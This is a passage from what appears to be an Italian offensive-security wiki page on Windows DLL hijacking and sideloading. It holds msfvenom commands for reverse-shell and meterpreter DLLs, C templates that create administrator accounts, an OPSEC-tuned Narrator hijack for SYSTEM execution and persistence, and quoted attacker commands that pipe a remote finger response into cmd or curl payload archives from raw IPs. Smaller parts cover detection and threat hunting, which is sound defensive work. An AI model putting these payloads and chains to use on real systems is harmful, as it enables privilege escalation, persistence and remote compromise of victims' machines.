- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** spostano l’esecuzione nel codice dell’attaccante durante l’inizializzazione del CLR, prima che venga eseguita la logica dell’applicazione legittima.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** può consentire a un’applicazione con attendibilità totale di caricare assembly non firmati o manomessi senza che la convalida del nome sicuro fallisca.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** evita i reindirizzamenti delle policy dell’editore verso assembly più recenti.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** rende più deterministica la selezione del runtime.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** è particolarmente interessante perché il **CLR disabilita la propria visibilità ETW** tramite la configurazione, anziché essere l’impianto a modificare `EtwEventWrite` in memoria.

Schema operativo osservato nelle campagne recenti:
- La fase 1 deposita `setup.exe`, `setup.exe.config` e assembly locali.
- La fase 2 li copia in una cartella **AppData per gli aggiornamenti** dall’aspetto credibile, rinomina l’host con un nome come `update.exe` e lo riavvia tramite un’**attività pianificata**.
- La fase 3 verifica il contesto di esecuzione (per esempio, che il processo padre previsto sia `svchost.exe` di Utilità di pianificazione) prima di caricare la DLL o l’export del RAT finale.

Spunti per la ricerca di minacce:
- **Eseguibili .NET** firmati o comunque legittimi eseguiti con file **`.config`** sospetti nelle vicinanze, in posizioni scrivibili dall’utente.
- File `.config` contenenti **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** o **`etwEnable enabled="false"`**.
- Attività pianificate che riavviano binari di aggiornamento rinominati da **`%LOCALAPPDATA%`** o da directory `\bin\update\` specifiche dell’applicazione.
- Catene padre/figlio in cui un’attività pianificata avvia un host .NET attendibile che carica immediatamente assembly non forniti dal produttore dalla propria directory.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Eccezioni all’ordine di ricerca delle DLL secondo la documentazione di Windows

La documentazione di Windows segnala alcune eccezioni all’ordine standard di ricerca delle DLL:

- Quando viene incontrata una **DLL con lo stesso nome di una già caricata in memoria**, il sistema salta la normale ricerca. Verifica invece la presenza di un reindirizzamento e di un manifesto, prima di ricorrere alla DLL già in memoria. **In questo scenario, il sistema non esegue alcuna ricerca della DLL**.
- Se la DLL è riconosciuta come una **DLL nota** per la versione corrente di Windows, il sistema usa la propria versione della DLL nota, insieme a tutte le DLL da cui dipende, **senza eseguire la ricerca**. La chiave di registro **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contiene un elenco di queste DLL note.
- Se una **DLL ha delle dipendenze**, la ricerca delle DLL da cui dipende viene eseguita come se fossero indicate soltanto tramite i rispettivi **nomi dei moduli**, indipendentemente dal fatto che la DLL iniziale sia stata individuata tramite un percorso completo.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Escalation dei privilegi

**Requisiti**:

- Individuare un processo che opera o opererà con **privilegi diversi** (movimento orizzontale o laterale) e al quale **manca una DLL**.
- Assicurarsi di avere **accesso in scrittura** a una qualsiasi **directory** in cui verrà **cercata** la **DLL**. Può trattarsi della directory dell’eseguibile o di una directory inclusa nel percorso di ricerca del sistema.

Questi prerequisiti sono insoliti nelle configurazioni predefinite: gli eseguibili privilegiati di norma non hanno dipendenze DLL mancanti e gli utenti standard normalmente non possono scrivere nelle directory incluse nel percorso di ricerca del sistema. Gli ambienti configurati in modo errato possono comunque presentare entrambe le condizioni.\
Se i requisiti sono soddisfatti, consulta il progetto [UACME](https://github.com/hfiref0x/UACME). Sebbene il suo obiettivo principale sia il bypass di UAC, contiene PoC di DLL hijacking per specifiche versioni di Windows che spesso possono essere adattate alla directory scrivibile individuata.

Tieni presente che puoi **verificare i tuoi permessi in una cartella** eseguendo:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

E **controlla i permessi di tutte le cartelle all'interno di PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Puoi anche controllare le importazioni di un eseguibile e le esportazioni di una dll con:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Per una guida completa su come **sfruttare il DLL Hijacking per aumentare i privilegi** disponendo dei permessi di scrittura in una **cartella del percorso di sistema**, consulta:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Strumenti automatizzati

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)verificherà se disponi dei permessi di scrittura su una qualsiasi cartella nel PATH di sistema.\
Altri strumenti automatizzati utili per individuare questa vulnerabilità sono le **funzioni di PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ e _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Esempio

Se trovi uno scenario sfruttabile, una delle cose più importanti per sfruttarlo con successo è **creare una DLL che esporti almeno tutte le funzioni che l'eseguibile importerà da essa**. Tieni comunque presente che il DLL Hijacking è utile per [passare dal livello di integrità Medium al livello High **(aggirando UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) oppure da[ **High Integrity a SYSTEM**](../index.html#from-high-integrity-to-system)**.** Puoi trovare un esempio di **come creare una DLL valida** in questo studio sul DLL hijacking incentrato sul suo utilizzo per l'esecuzione: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Inoltre, nella **prossima sezio**ne puoi trovare alcuni **codici DLL di base** che potrebbero essere utili come **modelli** o per creare una **DLL che esporti funzioni non richieste**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Creazione e compilazione di DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proxy delle DLL**

In sostanza, un **proxy DLL** è una DLL capace di **eseguire il tuo codice malevolo quando viene caricata**, ma anche di **esporre** le funzioni e **funzionare** come **previsto**, **inoltrando tutte le chiamate alla libreria reale**.

Con lo strumento [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) o [**Spartacus**](https://github.com/Accenture/Spartacus) puoi **indicare un eseguibile e selezionare la libreria** per cui vuoi creare un proxy e **generare una DLL proxy**, oppure **indicare la DLL** e **generare una DLL proxy**.

### **Meterpreter**

**Ottieni una reverse shell (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Ottenere un meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Crea un utente (x86, non ho visto una versione x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>La tua

In molti casi, la DLL che compili deve **esportare tutte le funzioni importate dal processo vittima**. Se manca un'esportazione necessaria, il binario non riesce a risolverla e l'exploit fallisce.

<details>
<summary>Modello di DLL in C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Esempio di DLL in C++ con creazione di un utente</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL C alternativa con punto di ingresso del thread</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT con inizializzazione attivata da una funzione esportata

Una **libreria condivisa .NET NativeAOT** autonoma può essere usata come DLL nativa predisposta senza implementare esplicitamente `DllMain`. Esporta metodi C# statici con `[UnmanagedCallersOnly(EntryPoint = "...")]`; quando l'host nativo chiama uno di questi punti di ingresso generati dal compilatore, NativeAOT inizializza il modulo e un metodo `[ModuleInitializer]` viene eseguito prima del corpo C# esportato. Il file risultante non richiede un runtime .NET installato separatamente.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

La DLL deve comunque avere i **nomi delle funzioni esportate e le firme compatibili con l'ABI** che l'host selezionato richiama effettivamente. Stub minimi possono essere sufficienti ad attivare l'inizializzazione, ma l'assenza di funzioni esportate può impedire il caricamento e una firma errata può compromettere la chiamata. Elenca le funzioni importate dall'host e verifica il risultato con `dumpbin /exports payload.dll` prima di rinominare il file risultante con il nome della dipendenza atteso dall'host.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL NativeAOT minima con funzioni esportate</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configura il progetto come una libreria condivisa nativa per Windows autosufficiente:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Posiziona la DLL rinominata accanto all'eseguibile vulnerabile copiato e avvia l'host tramite il percorso di codice che chiama l'export compatibile. Questo approccio basato sull'inizializzatore evita di eseguire operazioni complesse direttamente in `DllMain`, ma i prerequisiti per il sideload restano invariati: il loader deve risolvere la dipendenza per nome, selezionare la directory dell'applicazione e non risolverla prima tramite KnownDLLs, un modulo già caricato, il reindirizzamento SxS o flag restrittivi di `LOAD_LIBRARY_SEARCH_*`. <sup>[[26]](#references)[[30]](#references)</sup>

Per i template nativi convenzionali, consulta [payload C per Windows](../windows-c-payloads.md). Un primo stadio caricato tramite sideload può successivamente eseguire [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ma si tratta di una tecnica di injection distinta, non di una parte della risoluzione delle DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Rilevamento: caricamenti di librerie con DLL mascherate

Elastic Defend 9.5.0 arricchisce un evento di caricamento di libreria con `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` quando il file caricato non è firmato da Microsoft e il suo nome coincide con una voce nell'inventario, memorizzato nella cache di Elastic, dei nomi delle DLL di Windows e di sistema. L'analisi dei nomi dei file rispetto all'inventario, della posizione di sistema e della firma viene così eseguita dal sensore sull'endpoint; la query EQL principale può quindi essere ridotta a:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Considera l’arricchimento un elemento di correlazione ad alto valore, non una prova sufficiente di per sé. La confidenza aumenta quando un host firmato carica la DLL dalla propria directory **scrivibile dall’utente**, la DLL è priva di firma o non attendibile e `dll.Ext.relative_file_creation_time` mostra che è stata creata poco prima del caricamento. Limita le esclusioni alla combinazione esatta di editore + processo host + percorso di installazione; non escludere globalmente un nome di DLL in conflitto, perché programmi di installazione e applicazioni legittimi possono distribuire librerie private con nomi simili a quelli delle librerie di sistema.<sup>[[26]](#references)</sup>

Sui sensori privi di questo arricchimento, approssima il comportamento correlando un nome di DLL in conflitto con un percorso di caricamento non di sistema, una firma Microsoft assente o non attendibile e un breve intervallo tra la creazione del file e il caricamento. Questo richiede un inventario aggiornato dei nomi delle DLL ed esclusioni mirate per `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` e altri percorsi di distribuzione approvati.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Caso di studio: DLL hijacking della localizzazione OneCore TTS di Narrator (accessibilità/tecnologie assistive)

All’avvio, Windows Narrator.exe continua a cercare una DLL di localizzazione prevedibile e specifica per la lingua, che può essere sfruttata per l’esecuzione di codice arbitrario e la persistenza.<sup>[[7]](#references)</sup>

Dati principali
- Percorso cercato (build attuali): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Percorso precedente (build meno recenti): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Se nel percorso OneCore è presente una DLL scrivibile e controllata da un attaccante, viene caricata e `DllMain(DLL_PROCESS_ATTACH)` viene eseguito. Non sono necessarie esportazioni.

Individuazione con Procmon
- Filtro: `Process Name is Narrator.exe` e `Operation is Load Image` oppure `CreateFile`.
- Avvia Narrator e osserva il tentativo di caricamento dal percorso indicato sopra.

DLL minima
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Silenzio OPSEC
- Un hijack ingenuo produrrà output vocale o evidenzierà elementi dell'interfaccia. Per non dare nell'occhio, all'attach enumera i thread di Narrator, apri il thread principale (`OpenThread(THREAD_SUSPEND_RESUME)`) e sospendilo con `SuspendThread`; prosegui nel tuo thread. Consulta il PoC per il codice completo.<sup>[[8]](#references)</sup>

Attivazione e persistenza tramite la configurazione di Accessibilità
- Contesto utente (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Con la configurazione precedente, l'avvio di Narrator carica la DLL predisposta. Sul desktop protetto (schermata di accesso), premi CTRL+WIN+ENTER per avviare Narrator; la tua DLL viene eseguita come SYSTEM sul desktop protetto.

Esecuzione come SYSTEM attivata tramite RDP (movimento laterale)
- Consenti il livello di sicurezza RDP classico: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Connettiti all'host tramite RDP e, nella schermata di accesso, premi CTRL+WIN+ENTER per avviare Narrator; la tua DLL viene eseguita come SYSTEM sul desktop protetto.
- L'esecuzione si interrompe quando la sessione RDP si chiude: esegui tempestivamente l'iniezione o la migrazione.

Porta il tuo strumento di accessibilità (BYOA)
- Puoi clonare una voce del registro relativa a uno strumento di accessibilità (AT) integrato (ad esempio, CursorIndicator), modificarla affinché punti a un binario o a una DLL arbitraria, importarla e poi impostare `configuration` sul nome di quell'AT. Questo consente di eseguire codice arbitrario tramite il framework di Accessibilità.

Note
- Scrivere in `%windir%\System32` e modificare i valori HKLM richiede privilegi di amministratore.
- Tutta la logica del payload può risiedere in `DLL_PROCESS_ATTACH`; non sono necessari export.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Caso di studio: CVE-2025-1729 - Escalation dei privilegi tramite TPQMAssistant.exe

Questo caso mostra un **Phantom DLL Hijacking** nel TrackPoint Quick Menu di Lenovo (`TPQMAssistant.exe`), identificato come **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Dettagli della vulnerabilità

- **Componente**: `TPQMAssistant.exe` situato in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Attività pianificata**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` viene eseguita ogni giorno alle 9:30 AM nel contesto dell'utente che ha effettuato l'accesso.
- **Permessi della directory**: `CREATOR OWNER` dispone dei permessi di scrittura, consentendo agli utenti locali di inserirvi file arbitrari.
- **Comportamento di ricerca delle DLL**: tenta di caricare `hostfxr.dll` prima dalla propria directory di lavoro e registra "NAME NOT FOUND" se il file manca, indicando che la ricerca nella directory locale ha la precedenza.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementazione dell'exploit

Un attaccante può collocare uno stub `hostfxr.dll` malevolo nella stessa directory, sfruttando la DLL mancante per ottenere l'esecuzione di codice nel contesto dell'utente:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Flusso dell'attacco

1. Come utente standard, colloca `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Attendi che l'attività pianificata venga eseguita alle 9:30 nel contesto dell'utente corrente.
3. Se un amministratore ha effettuato l'accesso quando l'attività viene eseguita, la DLL malevola viene eseguita nella sessione dell'amministratore con un livello di integrità medio.
4. Concatena le tecniche standard di bypass di UAC per passare dal livello di integrità medio ai privilegi SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Caso di studio: dropper MSI con CustomAction + DLL side-loading tramite un host firmato (wsc_proxy.exe)

Gli attori delle minacce combinano spesso dropper basati su MSI e DLL side-loading per eseguire payload all'interno di un processo attendibile e firmato.<sup>[[10]](#references)</sup>

Panoramica della catena
- L'utente scarica un MSI. Una CustomAction viene eseguita silenziosamente durante l'installazione tramite interfaccia grafica (ad esempio, LaunchApplication o un'azione VBScript), ricostruendo la fase successiva a partire dalle risorse incorporate.
- Il dropper scrive un EXE legittimo e firmato e una DLL malevola nella stessa directory (coppia di esempio: wsc_proxy.exe firmato da Avast + wsc.dll controllata dall'attaccante).
- Quando viene avviato l'EXE firmato, l'ordine di ricerca delle DLL di Windows carica per prima wsc.dll dalla directory di lavoro, eseguendo il codice dell'attaccante all'interno di un processo padre firmato (ATT&CK T1574.001).

Analisi dell'MSI (cosa cercare)
- Tabella CustomAction:
  - Cerca voci che eseguono file eseguibili o VBScript. Esempio di schema sospetto: LaunchApplication che esegue un file incorporato in background.
  - In Orca (Microsoft Orca.exe), esamina le tabelle CustomAction, InstallExecuteSequence e Binary.
- Payload incorporati o suddivisi nel CAB dell'MSI:
  - Estrazione amministrativa: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Oppure usa lessmsi: lessmsi x package.msi C:\out
  - Cerca più piccoli frammenti che vengono concatenati e decrittati da una CustomAction VBScript. Flusso comune:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Sideloading pratico con wsc_proxy.exe
- Colloca questi due file nella stessa cartella:
  - wsc_proxy.exe: host legittimo firmato (Avast). Il processo tenta di caricare wsc.dll per nome dalla propria directory.
  - wsc.dll: DLL dell’attaccante. Se non sono richiesti export specifici, DllMain può essere sufficiente; altrimenti, crea una DLL proxy e inoltra gli export richiesti alla libreria originale, eseguendo il payload in DllMain.
- Crea un payload DLL minimale:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Per i requisiti relativi alle esportazioni, usa un framework di proxying (ad esempio, DLLirant/Spartacus) per generare una DLL che inoltri le chiamate ed esegua anche il tuo payload.

- Questa tecnica si basa sulla risoluzione dei nomi delle DLL da parte del binario host. Se l'host usa percorsi assoluti o flag di caricamento sicuro (ad esempio, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), l'hijack potrebbe fallire.
- KnownDLLs, SxS e le esportazioni inoltrate possono influenzare l'ordine di precedenza e devono essere considerati nella scelta del binario host e dell'insieme delle esportazioni.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Triadi firmate + payload cifrati (caso di studio ShadowPad)

Check Point ha descritto come Ink Dragon distribuisca ShadowPad usando una **triade di tre file** per confondersi con il software legittimo, mantenendo cifrato su disco il payload principale:<sup>[[12]](#references)</sup>

1. **EXE host firmato** – vengono sfruttati prodotti di fornitori come AMD, Realtek o NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Gli attaccanti rinominano l'eseguibile per farlo sembrare un binario di Windows (per esempio `conhost.exe`), ma la firma Authenticode rimane valida.
2. **DLL loader malevola** – viene collocata accanto all'EXE con un nome atteso (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). La DLL è di solito un binario MFC offuscato con il framework ScatterBrain; il suo unico compito è individuare il blob cifrato, decifrarlo e mappare ShadowPad in memoria in modo riflessivo.
3. **Blob del payload cifrato** – spesso archiviato come `<name>.tmp` nella stessa directory. Dopo aver mappato in memoria il payload decifrato, il loader elimina il file TMP per distruggere le prove forensi.

Note sulle tecniche operative:

* Rinominare l'EXE firmato (mantenendo l'originale `OriginalFileName` nell'header PE) gli permette di spacciarsi per un binario di Windows pur conservando la firma del fornitore; replica quindi l'abitudine di Ink Dragon di collocare binari dall'aspetto di `conhost.exe` che in realtà sono utility AMD/NVIDIA.
* Poiché l'eseguibile rimane attendibile, per la maggior parte dei controlli basati su allowlist è sufficiente che la tua DLL malevola si trovi accanto a esso. Concentrati sulla personalizzazione della DLL loader; il processo principale firmato può in genere essere eseguito senza modifiche.
* Il decryptor di ShadowPad si aspetta che il blob TMP si trovi accanto al loader e sia scrivibile, così da poter azzerare il file dopo la mappatura. Mantieni la directory scrivibile finché il payload non viene caricato; una volta che si trova in memoria, il file TMP può essere eliminato senza compromettere l'OPSEC.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Stager LOLBAS + catena di sideloading di un archivio a fasi (finger → tar/curl → WMI)

Gli operatori abbinano il DLL sideloading a LOLBAS affinché l'unico artefatto personalizzato su disco sia la DLL malevola accanto all'EXE attendibile:<sup>[[1]](#references)</sup>

- **Loader di comandi remoti (Finger):** PowerShell, eseguito in modalità nascosta, avvia `cmd.exe /c`, recupera i comandi da un server Finger e li passa tramite pipe a `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` recupera testo da TCP/79; `| cmd` esegue la risposta del server, consentendo agli operatori di cambiare il secondo stadio sul lato server.

- **Download ed estrazione integrati:** Scarica un archivio con un'estensione innocua, lo estrae e prepara il file da caricare tramite sideloading e la DLL in una cartella `%LocalAppData%` casuale:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` nasconde l'avanzamento e segue i reindirizzamenti; `tar -xf` usa tar integrato in Windows.

- **Avvio tramite WMI/CIM:** Avvia l'EXE tramite WMI, in modo che la telemetria mostri un processo creato da CIM mentre carica la DLL nella stessa directory:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funziona con i binari che preferiscono le DLL locali (ad es., `intelbq.exe`, `nearby_share.exe`); il payload (ad es., Remcos) viene eseguito sotto il nome attendibile.

- **Rilevamento:** Generare un avviso per `forfiles` quando `/p`, `/m` e `/c` compaiono insieme; è insolito al di fuori degli script amministrativi.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Caso di studio: dropper NSIS + sideload del Bitdefender Submission Wizard (Chrysalis)

Una recente intrusione di Lotus Blossom ha sfruttato una catena di aggiornamento attendibile per distribuire un dropper impacchettato con NSIS, che ha predisposto un sideload di DLL e payload eseguiti interamente in memoria.<sup>[[13]](#references)</sup>

Sequenza operativa
- `update.exe` (NSIS) crea `%AppData%\Bluetooth`, lo contrassegna come **HIDDEN**, deposita una copia rinominata del Bitdefender Submission Wizard `BluetoothService.exe`, un file malevolo `log.dll` e un blob cifrato `BluetoothService`, quindi avvia l'EXE.
- L'EXE host importa `log.dll` e chiama `LogInit`/`LogWrite`. `LogInit` carica il blob tramite mmap; `LogWrite` lo decifra con un flusso personalizzato basato su LCG (costanti **0x19660D** / **0x3C6EF35F**, materiale della chiave derivato da un hash precedente), sovrascrive il buffer con lo shellcode in chiaro, libera la memoria temporanea e vi trasferisce l'esecuzione.
- Per evitare una IAT, il loader risolve le API calcolando gli hash dei nomi esportati con **FNV-1a basis 0x811C9DC5 + prime 0x1000193**, quindi applica un rimescolamento finale in stile Murmur (**0x85EBCA6B**) e confronta i risultati con hash di destinazione che includono un salt.

Shellcode principale (Chrysalis)
- Decifra un modulo principale simile a un PE ripetendo operazioni di addizione/XOR/sottrazione con la chiave `gQ2JR&9;` per cinque passaggi, quindi carica dinamicamente `Kernel32.dll` → `GetProcAddress` per completare la risoluzione delle importazioni.
- Ricostruisce a runtime le stringhe dei nomi delle DLL tramite trasformazioni di rotazione dei bit/XOR per ciascun carattere, quindi carica `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Usa un secondo resolver che percorre la **PEB → InMemoryOrderModuleList**, analizza ogni tabella delle esportazioni in blocchi di 4 byte con un rimescolamento in stile Murmur e ricorre a `GetProcAddress` solo se l'hash non viene trovato.

Configurazione incorporata e C2
- La configurazione si trova nel file `BluetoothService` depositato, all'**offset 0x30808** (dimensione **0x980**), e viene decifrata con RC4 usando la chiave `qwhvb^435h&*7`, rivelando l'URL del C2 e lo User-Agent.
- I beacon costruiscono un profilo dell'host con campi separati da punti, antepongono il tag `4Q`, quindi cifrano il risultato con RC4 usando la chiave `vAuig34%^325hGV` prima di `HttpSendRequestA` tramite HTTPS. Le risposte vengono decifrate con RC4 e smistate in base al tag (`4T` shell, `4V` esecuzione di processi, `4W/4X` scrittura di file, `4Y` lettura/esfiltrazione, `4\\` disinstallazione, `4` enumerazione di unità/file e casi di trasferimento a blocchi).
- La modalità di esecuzione è determinata dagli argomenti della CLI: nessun argomento = installazione della persistenza (servizio/chiave Run) che punta a `-i`; `-i` riavvia sé stesso con `-k`; `-k` salta l'installazione ed esegue il payload.

Loader alternativo osservato
- La stessa intrusione ha depositato Tiny C Compiler ed eseguito `svchost.exe -nostdlib -run conf.c` da `C:\ProgramData\USOShared\`, con `libtcc.dll` accanto. Il codice sorgente C fornito dall'attaccante incorporava shellcode, veniva compilato ed eseguito in memoria senza scrivere un PE su disco. Riprodurre con:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Questa fase di compilazione ed esecuzione basata su TCC importava `Wininet.dll` in fase di esecuzione e recuperava uno shellcode di seconda fase da un URL predefinito nel codice, creando un loader flessibile che si spacciava per un'esecuzione del compilatore.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading tramite host firmato con proxy degli export e mantenimento in attesa del thread dell'host

